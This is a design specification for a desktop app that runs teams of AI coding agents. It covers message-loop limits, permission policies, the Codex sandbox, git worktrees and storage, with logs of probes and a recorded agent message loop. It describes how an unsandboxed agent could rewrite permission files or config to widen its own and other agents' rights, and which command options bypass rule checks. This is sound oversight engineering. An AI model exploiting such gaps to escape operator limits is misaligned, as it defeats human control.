2. *A signal for an exchange* (T-28 and W1.11 replaced the hard stop of 2026-11-21: no limit refuses or holds a message, W spec A.8). The app counts the plain messages (kind `message`, not the task messages) between two employees in BOTH directions together. `EXCHANGE_LIMIT` is 8 messages in `EXCHANGE_WINDOW`, 5 minutes (a rolling window; `TowerConfig::exchange_window` holds the value, so a test can give a short one). A `send` or an `employee_start` that would be the 9th is refused before it is stored. The tool returns an error: `The app stopped this exchange: you and <Name> sent each other 8 messages in the last 5 minutes. Do not send again. End your turn now. If work is still open, write it in your task or report and wait for the operator.` The messages of the operator are not rows of `messages` and are never counted or refused. A task assignment or status between the same two employees is not blocked (it has its own limit). The old limits stay as they are.
3. *The operator sees it* (W1.11). At the first message of a pair over a limit (8 plain messages between the two in 5 minutes, 30 from one to the other in an hour, or 60 task messages in an hour), the app sends ONE `notice` of the kind `loop_suspected` for that pair and hour (see `docs/ipc-final.md`), and makes ONE check task "Check a possible loop: <A> and <B>". The task goes to the Efficiency Officer (`efficiency-officer`) when the team has one; otherwise it stays on the board with no assignee. Since W1.14 this check task counts against the limits of the check tasks (`docs/spec-projects-delivery.md` C.5): one for each pair and hour, and at most `daily_limit` check tasks in 24 hours for the floor (`floor.toml`, table `[efficiency]`, default 6; 0 = no check task). Over that limit the notice still goes out, with no check task. The UI shows an information toast that stays, with the button "Open" for the tab of the employee that went over the limit, and one row in the list "Team activity". `employee_remove` of an employee with waiting messages is refused, and the answer lists them.
4. *A softer signal.* The 5th message of a window for a pair succeeds, and the answer of the tool ends with one more line: `Note: you and <Name> exchanged 5 messages in a few minutes. Send again only for new work or a real question.`

### 4.6 Instructions for agents

At start, the app gives each session a text with: the role and its goals, the name of the manager and
the direct reports, the task and message rules, and the worktree path.
Claude: `--append-system-prompt` (VERIFIED flag). Codex: `-c developer_instructions=...` (PROBED). OpenCode: the variable `TOWER_INSTRUCTIONS`; the plugin adds its text to the system prompt (the hook `experimental.chat.system.transform`). How this mixes with an `AGENTS.md` in the folder is NOT TRACED.

Role texts are files in the app data folder. The operator can edit them.

### 4.7 Permission policy (D3)

Each role has a policy. The adapter maps the policy to the settings of the CLI at start. The app always gives the mode explicitly.

| Policy | Meaning | Default for |
|---|---|---|
| `read_only` | Can read and use the MCP tools. No file edits, except the report files in `.swarm/reports/`. | CEO, Project Manager |
| `edit_in_worktree` | Edits inside its task worktree and the report files without a prompt. An edit of a file of the main checkout prompts. Other actions prompt, unless a rule that the operator set for the floor allows them (changed 2026-11-21, see below). | Engineer, other workers |
| `ask_always` | Each action prompts. | Operator choice. Claude and OpenCode only |

A prompt sets the status to `question`. The operator answers it in the terminal tab. Version 1 has no approval by a manager agent.

**OpenCode mapping.** The config of the session (`OPENCODE_CONFIG_CONTENT`, 4.2) has a `permission` object. The last rule that matches wins. The keys of the config are sorted, and `*` sorts before the path rules, so the path rules win. `bash` is the object `{"*": …}`: OpenCode merges it with the rules in the config files of the operator, and a more specific rule of the operator wins.
For each policy, the `edit` rules for `.swarm/floor.toml`, `.swarm/.gitignore`, `.swarm/employees/**`, `.swarm/assets/**` and `.swarm/state/**` are `deny`. OpenCode has no sandbox, so `bash: allow` is as open as Codex with `danger-full-access`: only the role instructions limit the agent.

| Policy | `edit` | `bash` |
|---|---|---|
| `read_only` | `ask`; `allow` under `.swarm/reports/` | `allow` |
| `edit_in_worktree` | `allow` | `allow` |
| `ask_always` | `ask` | `ask` |

The rules of the floor for commands with no question (below) are for Claude only. OpenCode does not use them.

**Claude mapping (item N12, closed in M3, 2026-11-21).** The modes of `--permission-mode` are `acceptEdits`, `auto`, `bypassPermissions`, `manual`, `dontAsk`, `plan` (PROBED list).
Changed in M3 (2026-11-21): the app uses `manual` for each policy, and `acceptEdits` only for `edit_in_worktree` in a floor that is not a git repository (no worktree exists there, so the old rule stays). The allow rules go in the `--settings` JSON, with the rule `mcp__tower`:

| Policy | `--permission-mode` | Allow rules besides `mcp__tower` and the rules of the floor (app config) |
|---|---|---|
| `read_only` | `manual` | `Edit(//<floor>/.swarm/reports/**)` and `Edit(./.swarm/reports/**)` |
| `edit_in_worktree`, floor is a git repository | `manual` | the same two rules for `.swarm/worktrees/**` and for `.swarm/reports/**` |
| `edit_in_worktree`, no git repository | `acceptEdits` | none |
| `ask_always` | `manual` | none (also not the rules of the floor) |

The deny rules for `.swarm/floor.toml`, `.gitignore`, `employees/**`, `assets/**` and `state/**` stay for all policies. The setup session has no app server and no rule, and it keeps `acceptEdits`.

PROBED with `claude -p --model haiku` (2.1.330, six calls; evidence in `/tmp/agent-tower-review/m3/probe/`):
1. `manual` with `Edit(//<floor>/.swarm/worktrees/**)` and `Edit(//<floor>/.swarm/reports/**)`: the tools Write and Edit change a file under those folders with no question (also the new files). A Write in the main checkout, and an Edit of `notes.txt` in the main checkout, are not allowed (they would ask). A Write to `.swarm/employees/c.md` of the main floor is refused by the deny rule.
2. The same with the relative rules `Edit(./.swarm/worktrees/**)` and `Edit(./.swarm/reports/**)`: the same result. The app writes both forms.
3. Control, no allow rule: each edit and each write is refused. So the allow rule is what opens the folders.
4. `read_only` shape (only the `reports` rules): a report file is written, the worktree files and the main checkout files are not.
5. A rule for `.swarm/worktrees/**` does not open `.swarm/employees/` of the main floor (a different path). It opens `.swarm/worktrees/<task>/.swarm/employees/d.md`: that is a file of the task branch (a copy of the tracked file), and its merge is a decision of the `pm` and of the operator.
6. `Bash(touch:*)` in `allow`: `touch p5a.txt` runs, `mkdir p5b` is refused. So a rule of the floor of the form `Bash(command:*)` works. (A first try with `git status` was muddied by the RTK hook of the operator, which rewrites the command to `rtk git status`: a rule must match the command after the hooks.)

**Commands with no question (changed in M3, 2026-11-21; moved out of the project folder, 2026-11-21).** The operator lists Claude permission rules for a floor, for example `Bash(rtk cargo test:*)`. The app adds them to the allow list of each Claude employee of the floor, except an `ask_always` employee. **The list is in the app config, not in the project folder.** The first version kept it in `[permissions]` of `floor.toml`. A review showed that this is not safe: `floor.toml` is in the project folder, so a Codex employee (no enforced limits on this machine) or any shell command that is allowed can write it, and then each Claude employee of the floor gets those rules at its next start. So the list is now the table `[floor_permissions]` of the app config file (`programs.toml` in the config folder, mode 0600). Each key is the real absolute path of a floor, and the value is the array of its rules. An agent of the floor cannot change the file through the project. The app does not read `[permissions]` of `floor.toml` for a session any more. When a floor has no entry in the app config and its `floor.toml` has the old table, the app does not import it (an agent can have written it). It offers the rules that pass the check as a proposal (`floor_permissions_proposed`), and the operator saves them with one click. `floor_permissions_set` writes the app config and removes the old table from `floor.toml` (the rest of the file stays). `floor_forget` removes the entry of the floor. The setup session has no guard for this list any more, because the list is not in the project (the notice `permissions_restored` is removed).

**The check of a rule is not a security boundary. It is informed consent:** the operator must know what each rule gives. It cannot be complete: many programs write files or run other commands through their options (`sort -o`, `rg --pre`, `fd -x`, `gh`, `man -P`), and a rule with a `*` lets the agent add any option. See `docs/ipc-m3.md`, "The check of a rule". In short: 1 to 200 printable ASCII characters, one entry is exactly one rule. The check unwraps `rtk` and applies to the words after it (`rtk` alone, `rtk proxy` and the other `rtk` commands that run a command are refused). A list of programs that run other commands, change or destroy data, or send data out is refused, as a best effort (also a versioned name like `python3.12`). `git` rules must be exact: a `git` rule with a `*` is refused, because the agent could add `--output=<file>`. An exact `git` rule must name a subcommand of an allow list, and it must not have `--output`, `--exec`, `--ext-diff`, `--textconv` or `-c`. **Each `Bash` rule with a `*` gets a warning from `floor_permissions_set`** (the program runs with any arguments and no question, and many programs can write files or run other commands through their options). This warning is the real control. An exact `Bash` rule gets none. The build and package tools (`cargo`, `npm`, `make`, `cmake`, `poetry` and others) are allowed, because the operator wants `cargo test` with no question. They run the code of the project, so they get the stronger warning, also for an exact rule. `Read`, `Glob` and `Grep` need a relative path with no `..` and not `.swarm/state`. `WebFetch` takes only `domain:<host>`, and not an IP address, `localhost`, `.local` or `.internal`. A rule must match the command after the hooks of the operator (with the RTK hook, `cargo test` is `rtk cargo test`). The operator sets the list in the settings panel (section "Commands with no question"); the commands are `floor_permissions_get`, `floor_permissions_set` and `floor_permissions_proposed`. A rule applies at the next start of a session. The limits that stay: a Codex employee has no enforced limits on this machine, so it can also write the app config file if it tries. The move takes the list out of the project folder, and it does not sandbox Codex. The rules of a floor are stored by the path of the floor: if another floor takes that path, it gets those rules.

**Codex mapping: decision O7 (see section 9).** Two cases (sandbox on, sandbox off). **Decision of the operator, 2026-11-21: the sandbox is ON by default when it works on the machine.** The setting "Codex sandbox" in Settings (`[codex] sandbox` of the app config) has three stored states: **Automatic** (no key; the default: at a Codex start the app runs the probe; if it says `works`, Codex gets the sandbox, and if not, Codex starts with full access and the app sends ONE information notice in each run of the app), **Always** (`sandbox = true`: as before; a failing probe refuses the start with `SANDBOX_DOWN:`) and **Never** (`sandbox = false`: full access, no probe). An existing config with `sandbox = true` stays "Always"; a config with no key is now "Automatic" (before this decision it meant "off"). The app reads the setting at the start of each session, never for the setup session, and never for a Claude employee. The flags and the instructions of a start follow the EFFECTIVE state of that start. The contract is in `docs/ipc-final.md`.

- **Sandbox off: "Never", or "Automatic" with a sandbox that does not work (option B, as in M1 to M3).** Each Codex session starts with `-a on-request -s danger-full-access`. The CLI does not enforce `read-only` or `edit-in-worktree`; only the role instructions limit the agent. A "read-only" Codex CEO or Project Manager can write in the main checkout. This is the reason: the Codex sandbox does not work on this machine (PROBED): `bwrap` fails with `setting up uid map: Permission denied`, because Ubuntu 24.04 blocks unprivileged user namespaces (`kernel.apparmor_restrict_unprivileged_userns` = 1). With the sandbox on, each shell command fails and then asks for approval.
- **Sandbox on: "Always", or "Automatic" with a sandbox that works (option A, built and tested live on 2026-11-21; PROBED, evidence in `/tmp/agent-tower-review/sandbox/`).** The operator first added an AppArmor profile that lets `/usr/bin/bwrap` use user namespaces (one `sudo` step; **done on 2026-11-21**, the app cannot do it). The app has the command `codex_sandbox_probe` (it runs `bwrap --unshare-user --ro-bind / / true` in the PATH and environment of a session, 5 s at most), and the server refuses to choose "Always" unless the probe says `works`. Then the CLI enforces the policy, and an action outside it asks the operator (`PermissionRequest`, status `question`).

**A stored "Always" must work now (found by a review in the real app, 2026-11-21).** The setting is stored, so it survives a restart, and a system update can break `bwrap` (the AppArmor profile is gone, or the program is removed). The first build then showed the switch on and enabled, and each Codex command failed. Now the app runs the probe at each start of a Codex session in the states "Automatic" and "Always" (a `works` result counts for 60 s, a failure is probed again at the next start). In "Always", if the probe does not say `works`, the start is refused with `SANDBOX_DOWN: <Name> did not start: the Codex sandbox does not work on this machine now (<detail>). The setting "Codex sandbox" is "Always". ...` (the fact that matters comes first; wording of 2026-11-21) (the operator, a resume, "Resume the last team", and a start by an employee through `employee_start`, `send` or `task_assign`). In "Always" the app does not fall back to full access, because a silent fall back would give an employee more rights than the operator chose. In "Automatic" the operator chose the fall back (decision of 2026-11-21), and it is not silent: the app sends one information notice (`sandbox_auto_off`) in each run of the app, with the button "Open Settings", and the line "In effect now" in Settings says it. A Claude employee and the setup session are not affected. The app never changes the stored value: the operator turns the switch off in Settings, which is always allowed. The section "Codex sandbox" has one control with three choices (Automatic, Always, Never) and a line "In effect now"; a refusal in "Always" gives a toast with the button "Open Settings". The tools and the team resume send one `sandbox_down` notice in each 60 s. See `docs/ipc-final.md`.

Exact flags with the switch on (`crates/core/src/adapter/codex.rs`). `<floor>` is the working folder of the session, which is the floor folder (the session runs in the main checkout, 4.8). Each `-c` value is TOML.

| Policy | Flags after `-a on-request` |
|---|---|
| `read_only` | `-c default_permissions="agent_tower"`, `-c permissions.agent_tower.extends=":read-only"`, `-c permissions.agent_tower.filesystem={"<floor>/.swarm/reports"="write"}` |
| `edit_in_worktree`, git floor with worktrees | the same three, with `filesystem={"<floor>"="read","<floor>/.swarm/reports"="write","<floor>/.swarm/worktrees"="write",":slash_tmp"="write",":tmpdir"="write"}`. The entry `"<floor>"="read"` keeps the main checkout read-only also when the floor is inside `/tmp` or `$TMPDIR` (see below) |
| `edit_in_worktree`, no git repository | `-c default_permissions="agent_tower"`, `-c permissions.agent_tower.extends=":workspace"`, `-c permissions.agent_tower.filesystem={"<floor>/.swarm/floor.toml"="read","<floor>/.swarm/employees"="read","<floor>/.swarm/assets"="read","<floor>/.swarm/state"="read"}` (the floor folder is the workspace, as Claude gets `acceptEdits` there; the app files are read-only, as the Claude deny rules make them) |
| `ask_always` | refused, as before (see below) |

**Live test of the default "Automatic" with real Codex (PROBED 2026-11-21; evidence in `/tmp/agent-tower-review/sandbox2/live/`: `result.json`, `db.json`, `floor.db.sql`, the terminal logs `pm-*.txt` and `eng-*.txt`, the screenshots `00` to `08`, and `timeline.txt`).** The real app was built from the new code, with a fresh config that had no `[codex]` key, a git floor, and two Codex employees (`gpt-6-luna`, low effort): a read-only Project Manager and an `edit-in-worktree` Engineer. The `claude` program was a stand-in. Two Codex sessions started in all.
1. *Automatic is in effect.* `settings_get` gave `codexSandboxMode: "auto"`, `codexSandboxEffective: "on"`, `codexSandbox: true`. The section in Settings showed "In effect now: the sandbox is on." with "Automatic" chosen. `cmdline-pm-start.txt` has `-a on-request` and `-c default_permissions="agent_tower"` (the profile flags), and `cmdline-eng-start.txt` has them too. The config file kept no `[codex]` key.
2. *A message between two Codex employees through the Stop hook, with the sandbox on.* The operator pasted one line to the Project Manager while the Engineer ran a job of six `sleep 8` steps. The `messages` row 1 (pm to eng) was created at 306701 ms and had `delivered_at` 363652 ms, inside the working time of the Engineer (`working` at 296733, `idle` at 369335). The terminal of the Engineer shows the hook text "Messages from your team arrived while you worked ...". The Engineer said QUINCE and sent the answer "QUINCE DONE" (row 2, delivered to the Project Manager 4 ms after it was created). The job file `/tmp/sbx2-eng/log.txt` has the six steps, so a write in `/tmp` works in the sandbox.
3. *The answer "yes" to a Codex permission question.* The Project Manager (read-only) was asked to create `approve.txt` in the project folder. The sandbox blocked it, and Codex asked "Would you like to run the following command?" The status became `question`, the strip and the tab were amber (`05-question-*.png`). `pty_write` of `1` ("Yes, proceed") was enough (no Enter needed). The status went `question`, `working`, `idle` (status events 419882, 422609, 423756 ms). The file `approve.txt` has `YES`, and the strip and the amber tab cleared (`06-after-answer-*.png`). The terminal shows "You approved codex to run printf 'YES\n' > approve.txt this time".
4. *Network access is blocked.* The Engineer ran `curl -sS -m 5 https://example.com -o /dev/null; echo "exit=$?"` and reported `curl: (6) Could not resolve host: example.com` and `exit=6`. So the text in Settings ("no network access") is true; the failure is a DNS failure, not a time-out.
Finding, REPAIRED on 2026-11-21 (see 4.5, "Answers and exchanges"): the two employees sent "QUINCE DONE" to each other 24 times (the rows 2 to 24 of `messages`), because each delivered message ended with the line `Answer with the tool send(to="...", ...).` and the Project Manager sent the answer back. The models stopped it by themselves ("This repeats the prior message"). The app had no limit on a chain of messages between two employees. The line now says to answer only a message that gives work or asks a question, and the app refuses the 9th plain message between two employees in 5 minutes.

The hook program, the trust flags (`projects={...}`), the MCP flags, the instructions, the model and the effort do not change. With the sandbox off (also "Automatic" with a sandbox that does not work) the argument vector is byte for byte the old one (`crates/core/tests/adapter_snapshot.rs` and `adapter_codex_sandbox.rs`).

Why a permission profile and not `-s workspace-write` with `writable_roots` for a git floor: `workspace-write` always makes the working folder writable. PROBED with `codex debug prompt-input -a on-request -s workspace-write` (Codex 0.171.0): the rendered file system has `<entry access="write"><path>/tmp/sbx-cwd</path>` for the working folder, and `/tmp` and `$TMPDIR` too, with `read` entries for `.git`, `.agents`, `.codex` and `.aws` inside it. The session runs in the main checkout, so that mode would leave the main checkout writable. The profile has no entry for the working folder, so the main checkout is read-only. The profile must extend `:read-only`: a profile with no `extends` made `codex debug prompt-input` fail with `failed to load AGENTS.md instructions ... fs sandbox helper failed ... bwr...` (the file system had no read root).

**Sources of each flag** (a `NOT TRACED` label means that nothing was run or read for it):
- `-a, --ask-for-approval`: `codex --help` (0.171.0): "`on-request`: The model decides when to ask the user for approval", "`never`: Never ask for user approval Execution failures are immediately returned to the model". Only these two values are in the help.
- `-s, --sandbox`: `codex --help`: "Select the sandbox policy to use when executing model-generated shell commands [possible values: read-only, workspace-write, danger-full-access]".
- `-c default_permissions`, `permissions.<name>.extends`, `permissions.<name>.filesystem.<path>`: the Codex config reference (`learn.chatgpt.com/docs/config-file/config-reference`, read on 2026-11-21 with a web fetch; the CLI has no config documentation installed, and `~/.codex` has none): `default_permissions`: "Name of the default permissions profile to apply to sandboxed tool calls." "Built-ins are `:read-only`, `:workspace`, and `:danger-full-access`;" "Don't combine with `sandbox_mode` or `[sandbox_workspace_write]`." `extends`: "Optional parent profile applied before this named profile." `filesystem.<path-or-glob>`: values `"read" | "write" | "deny"`. The Permissions page says: "Beta. Permission profiles are under active development and may change." "More specific entries override broader entries." The tokens `:slash_tmp` ("The `/tmp` folder, if it exists") and `:tmpdir` ("The `$TMPDIR` location, when one is available") are on the same page. The quotes come from a fetch tool that summarizes pages, so they are not checked word by word. **The flags are checked by the CLI itself**: `codex debug prompt-input` (it starts no model) renders the sandbox that Codex would use. For each of the three cases above it renders the entries that the table says (`crates/core/tests/adapter_codex_sandbox.rs`, last test, runs the real `codex` with a Codex home of its own). A wrong key gives an error: `sandbox_mode="bogus"` gives "unknown variant ... expected one of `read-only`, `workspace-write`, `danger-full-access`".
- A floor that is not a git repository: `:workspace` is the parent of the profile. `codex debug prompt-input` renders the working folder, `:slash_tmp` and `:tmpdir` as `write` and `:root` as `read` (the first build used `-s workspace-write`, which renders the same). The four `read` entries come from the live tests with `codex sandbox` (`instr/instr-C1-no-git-profile.txt`).

**What each policy gets** (rendered by `codex debug prompt-input`; PROBED live on 2026-11-21 with real Codex sessions, `gpt-6-luna`, low effort; evidence `s1`, `s1b`, `s2-first-run`, `s2b`, `s3` and `instr` in `/tmp/agent-tower-review/sandbox/`):
- `read_only`: `:root` is `read`; the only `write` entry is `<floor>/.swarm/reports`. PROBED live (`s1/result.json`: `probe.txt` was not made, `.swarm/reports/probe.md` has `YES`, no question). The employee still writes its report. Codex has no "read-only plus a writable folder" mode, so the profile (a read-only profile with one writable path) is used, and `-s read-only` is not.
- `edit_in_worktree` in a git floor: `write` for `.swarm/reports`, `.swarm/worktrees`, `/tmp` and `$TMPDIR`. The main checkout is not writable. PROBED live (`s2b/result.json`: `plum.txt` written in the worktree, `main.txt` in the main checkout gave `Read-only file system`, the report was written, no question). The app makes the two folders before it starts the session (a missing folder in an entry is no problem for Codex: PROBED with `codex sandbox`, `instr/`). The protected files under `.swarm/` (`floor.toml`, `employees/**`, and the others) are read-only there, because only two sub-folders of `.swarm/` are writable.
- `edit_in_worktree` with no git repository: the floor folder is writable (PROBED live, `s3/result.json`: `inside.txt` written with no question; a file outside, `/var/tmp/...`, blocked). `-s workspace-write` left `.swarm/floor.toml`, `.swarm/employees`, `.swarm/assets` and `.swarm/state` writable (PROBED with `codex sandbox`, `instr/instr-C0-no-git-as-built.txt`), unlike Claude (deny rules). So the case is now a profile that extends `:workspace` and makes those four paths `read` (PROBED live in `s3`: the append to `floor.toml` and the file in `employees/` were blocked, and `floor.toml` was unchanged).
- A floor folder inside `/tmp` or `$TMPDIR` (found on 2026-11-21 in the first run of `s2`): `:slash_tmp` and `:tmpdir` are `write`, so the whole main checkout was writable and Codex wrote `main.txt` there (`s2-first-run/result.json`, `instr/instr-edit-in-worktree-floor-in-tmp.txt`). The entry `"<floor>"="read"` repairs this: a more specific entry wins (PROBED in `s2b`, `instr/instr-B-floor-in-tmp-with-floor-read.txt`; test `the_real_codex_blocks_a_write_in_the_floor_that_is_inside_tmp`, red before the repair). A floor outside `/tmp` was already read-only (`instr/instr-A-floor-in-var-tmp.txt`).
- Network for commands: off by default in each case (the rendered text says "Network access is restricted."). To turn it on later (NOT built): add `-c permissions.agent_tower.network.enabled=true` for the profile cases (PROBED: the rendered text then says "Network access is enabled"), and `-c sandbox_workspace_write.network_access=true` for `workspace-write` (config reference: "Allow outbound network access inside the workspace-write sandbox"; PROBED: the rendered text then says "Network access is enabled"). The profile key `network.enabled` is documented as "Enable network access for commands in this permission profile."
- `ask_always` stays refused for Codex. `-a` has only `on-request` and `never`. `approval_policy = "untrusted"` ends with `approval_policy = "untrusted" is no longer supported; remove this setting` (PROBED with `codex debug prompt-input -c`). The config reference lists `on-failure` as deprecated (PROBED: `codex debug prompt-input -c 'approval_policy="on-failure"'` gives no error; what it does at run time is NOT TRACED), and `granular` (`approval_policy = { granular = { ... } }`) only chooses which prompt categories may show, not "ask before each action". So Codex still has no mode that asks before each action.

**MCP server of the app.** The MCP client is the Codex process itself. The Permissions page says "Local and remote MCP servers use their own process or transport", and the network section says the domain rules do not restrict "MCP server connections". PROBED live on 2026-11-21 (`s1/pm-6f37bfff.txt`: "Called tower.org_chart"): with the sandbox on, `tower.org_chart` answered, and `tower.task_update` worked in `s2b`. The MCP tools are not limited by the sandbox.

**Hooks.** The hooks page does not say if a hook command runs inside or outside the sandbox. PROBED live on 2026-11-21: with the sandbox on (`read_only` profile, `edit_in_worktree` profile, and the `:workspace` profile), `tower-hook` reached the app socket, and the app got the status events `starting`, `working` and `idle` (`s1/db.json`, `s2b/db.json`, `s3/db.json`), and `question` for a permission question (`s1b/db.json`, `PermissionRequest` hook). The `idle` event comes from the Stop hook. NOT TRACED: the delivery of a team message through the feedback of the Stop hook while the sandbox is on (no test had a message that arrived during a turn; the messages of `s2b` were delivered at the start and at idle).

**`bwrap` that Codex uses.** The CLI binary has the text "no system bwrap was found on PATH and no bundled codex-resources/bwrap binary was found next to the Codex executable". So it looks for `bwrap` in the PATH first, and then for its own copy. The own copy of this machine (`.../codex-linux-x64/vendor/x86_64-unknown-linux-musl/codex-resources/bwrap`) fails with the same `setting up uid map: Permission denied` (PROBED with the same command as the probe). It is at another path, so an AppArmor profile for `/usr/bin/bwrap` does not cover it. PROBED on 2026-11-21 with `strace -f -e trace=execve` on `codex sandbox` (`step0/strace-sandbox.txt`): when both exist, the CLI runs `/usr/bin/bwrap` (first `/usr/bin/bwrap --help`, then the real `bwrap --as-pid-1 ... --ro-bind / / ...`), and it never runs the bundled copy. The bundled copy is only for a machine with no `bwrap` in the PATH. The probe tests the `bwrap` of the PATH, so it tests the right one; the live sessions worked with the same PATH.

**Texts.** The employee instructions (`codex_permission_instructions` in `crates/core/src/app/bus.rs`) say that the CLI enforces the policy and asks the operator (sandbox in effect, with the real paths), or that only the instructions limit the employee (sandbox not in effect). They follow the EFFECTIVE state of that start (`StartContext::codex_sandbox`), so "Automatic" with a failing probe gives the second text. `floor_init.md` says both, with "if the Codex sandbox is in effect". Codex adds its own text to the prompt: for a profile it says "`sandbox_mode` is `workspace-write`: ... editing files in `cwd` and `writable_roots`" (PROBED). That text is wrong for the profile, so the model can try to write in the main checkout, get a sandbox error, and ask for approval. The app instructions say the main checkout is read-only. PROBED live: with the plain prompt (`s1`) the model tried the write, saw that the project folder is read-only, and reported it with no question. When the prompt said "if the sandbox blocks it, ask me for approval to run it outside the sandbox" (`s1b`), the model asked for approval (see the next paragraph). Whether a model asks for approval on its own, with no such order in the prompt: NOT TRACED (it did not in `s1`, `s2b` and `s3`).

**The permission question (PROBED live on 2026-11-21, `s1b`).** Codex asked "Would you like to run the following command? ... python -c ... Path('probe.txt').write_text('NO')" with the options "1. Yes, proceed (y)", "2. Yes, and don't ask again for commands that start with ...  (p)", "3. No, and tell Codex what to do differently (esc)" (`s1b/question-log.txt`, screenshot `s1b/2-question-screen.png`). The app status went to `question`, the top strip said "Maya (Project Manager) asks a question" with the button "Open" (amber), the tab was amber with "ASKS", and the character showed `?` (`s1b/result.json`, `question_dom`). The operator answered `esc` (option 3) through `pty_write`: the status went to `idle` (Codex stopped the turn: "Conversation interrupted"), the strip and the amber tab went away, and `probe.txt` was not made. Answers 1 and 2 were not tried (NOT TRACED).

**Git in a worktree.** The `.git` file of a task worktree points to the main repository, and the main `.git` is read-only in the profile. PROBED live (`s2b`) and with `codex sandbox` (`instr/instr-A-floor-in-var-tmp.txt`): in the worktree `git status` and `git diff` work (exit 0); `git add` and `git commit` fail with `Unable to create '<floor>/.git/worktrees/T-1/index.lock': Read-only file system` (exit 128). The app commits for the employee at review (commit `T-1: Plum file` made by the app in `s2b`), and the button "Merge into main" merged the branch, removed the worktree and the branch, and set the task to `done`. This is expected.

| Option | Result |
|---|---|
| A. The operator adds an AppArmor profile that lets `bwrap` use user namespaces (one `sudo` step, **done on 2026-11-21**) | Built; since the decision of 2026-11-21 it is the default when the probe says `works` ("Automatic"). PROBED live on 2026-11-21: with the profile and the switch on, the Codex sandbox enforces `read_only`, `edit_in_worktree` (git floor and no git) as the table above says, and the hooks, the MCP tools, the permission question, resume, the app commit and the merge work |
| B. Codex runs with `-s danger-full-access -a on-request` | Used for "Never", and for "Automatic" when the sandbox does not work. The CLI does not enforce the policy; only the role instructions limit the agent. A "read-only" Codex CEO or Project Manager can write in the main checkout |

### 4.8 Worktrees (D4)

Changed in M3 (2026-11-21). The first draft let the session of an employee run in its worktree. A session cannot change its folder, and one employee has one session. So the session stays in the main checkout, and the worktree is inside the floor folder, where the session can reach it.

- When a task is assigned to an employee with the policy `edit_in_worktree`, and the floor folder is the top of a git repository that has a commit, and the main checkout is on a branch, the app creates a worktree and a branch `task/<id>-<slug>` at `task_assign`, before it sends the task message. The folder is `{CWD}/.swarm/worktrees/<task-id>/`. The base is the branch that the main checkout has at that moment. The app stores the branch, the base branch, the base commit and the worktree folder in the task. The slug uses `[a-z0-9-]` only (at most 40 characters). A task that is given again keeps its worktree.
- The task message tells the employee: the absolute worktree path, the branch, "make all your changes inside this folder, never in the main checkout", "do not commit, the app commits for you", and the absolute path of the report file in the reports folder of the MAIN checkout.
- A floor that is not a git repository, that has no commit, that is a subfolder of a repository, or that has a detached HEAD gets no worktree. The task works as in M2: the message says that the employee edits the project folder directly, and `task_merge` says that there is nothing to merge and sets `done`. An employee with `read_only` or `ask_always` gets no worktree.
- When the task goes to `review`, the app commits the worktree (`git add -A`, `git commit`, message `<task-id>: <title>` and a line `By: <Name> (<Role>)`). If the repository has no user, the commit gets the name and an e-mail of the employee; else it keeps the identity of the operator. No change: no commit, and the note of the status event says so. The same snapshot runs before a merge. The Project Manager can read the diff with `task_diff` and the report file.
- The `pm`, the `ceo` and the operator decide the merge. `task_merge(task)` needs the status `review` or `blocked`. The app runs git, so the Project Manager keeps its `read_only` policy. Steps: (a) commit the worktree; (b) the main checkout must be on the base branch of the task, else the task is `blocked` with the reason; (c) `git status --porcelain --untracked-files=no` must show no change outside `.swarm/`, else `blocked` with the reason; (d) `git merge --no-ff --no-edit`, and on a conflict `git merge --abort`, status `blocked`, and the answer lists the files; (e) on success, status `done`, `git worktree remove`, `git branch -d`. The app never uses `--force`, `reset`, `checkout` in the main checkout, or `push`.
- The result goes to the caller (the tool answer), to the assignee and the assigner (a task message that waits when the receiver has no live session), and to the UI (`tasks-changed`, and a toast for `blocked`). The Project Manager assigns a conflict to an engineer.
- `task_diff(task)`: any employee of the floor. It returns `git diff --stat` and the patch of `<base commit>...<branch>`, cut at 60000 bytes with a note. For a task with no worktree it says so.
- The operator command `task_discard` removes the worktree (`git worktree remove --force`, on the task worktree only) and the branch (`git branch -D`, on the task branch only) of a task that is not `done`, and sets the status `blocked` with the note "discarded by the operator". The UI asks for a confirmation.
- Each git command of the app runs in an explicit folder, with `-c core.hooksPath=/dev/null` where a hook of the repository could run (a hook of the operator does not run for an app action), with a time limit, and with a fixed list of arguments. No task title becomes an argument that starts with `-`.
- The worktree has its own copy of each tracked file, `.swarm/employees/` too when the project tracks it. A change of that copy is a change of the task branch. Its merge is the decision of the `pm` and of the operator (see the probe in 4.7).
- All sessions run in the main checkout, read-only employees too.

### 4.9 Persistence

Each floor keeps its data in its own folder. The app keeps only the list of floor paths, and the settings that an agent of a floor must not change, in its own config folder. Changed 2026-11-21: the settings are the program paths, the logo key, the model names, and the rules of each floor for commands with no question (table `[floor_permissions]` of `programs.toml`, see 4.7).

```
{CWD}/.swarm/
    floor.toml            version, floor name, defaults (shareable)
    employees/
        ceo.md            one file for each employee: front matter (role, name, manager, CLI,
        pm.md             model, effort, policy) and the role text (shareable)
        ...
    assets/               logo, office image, employee icons (shareable)
    reports/              report files of tasks (4.10)
    state/                local only, never shared
        floor.db          SQLite: sessions (with CLI session IDs), tasks, task events,
                          messages, status events
        logs/             PTY output of each session, with a size limit and rotation
    worktrees/            one git worktree for each task in progress (4.8)
    .gitignore            ignores state/, worktrees/ (and reports/ by default)
```

- **Tasks are in SQLite** (`state/floor.db`), one file for each floor. Tables: `tasks`, `task_events`
  (each status change, assignment and comment, with time and author), `messages`, `sessions`, `status_events`.
  The file moves with the project folder. A person can query it with the `sqlite3` tool, and agents query it with `task_list(filter)`.
  The schema has a version number, and the app migrates an older file on import.
- The shareable part can go into git. Thus a second machine, or a second person, imports the same company.
- `state/` holds no secrets, but it is local. API keys are never in `.swarm/`. They are in the app config folder.
- Task worktrees are in `{CWD}/.swarm/worktrees/<task>/`, and git ignores that folder. Claude shows no trust dialog in a worktree at this location (PROBED at the repair check). Not traced (item N15): Claude can also load the `CLAUDE.md` of the main checkout from a parent folder, and a test runner that does not read `.gitignore` can collect the worktree copies.
  Sessions in a worktree get the absolute path of the main `.swarm/reports/`.

After an app restart, all employees and tasks are there. Sessions show as `stopped` and can be continued.
Changed in M3 (2026-11-21): before it kills the sessions at the close, the app stores the employees that had a live session (table `resume_marks` of `floor.db`). A manual stop of a session takes its employee out of the list. The office header shows the button "Resume the last team (N)" when the list is not empty. A click resumes each employee in order, managers first, with a pause of 2 s between two starts, in the background; the button shows the progress, and a start that fails shows as a toast and does not stop the others. The button resumes the employees of the list only. The contract is in `docs/ipc-m3.md`.
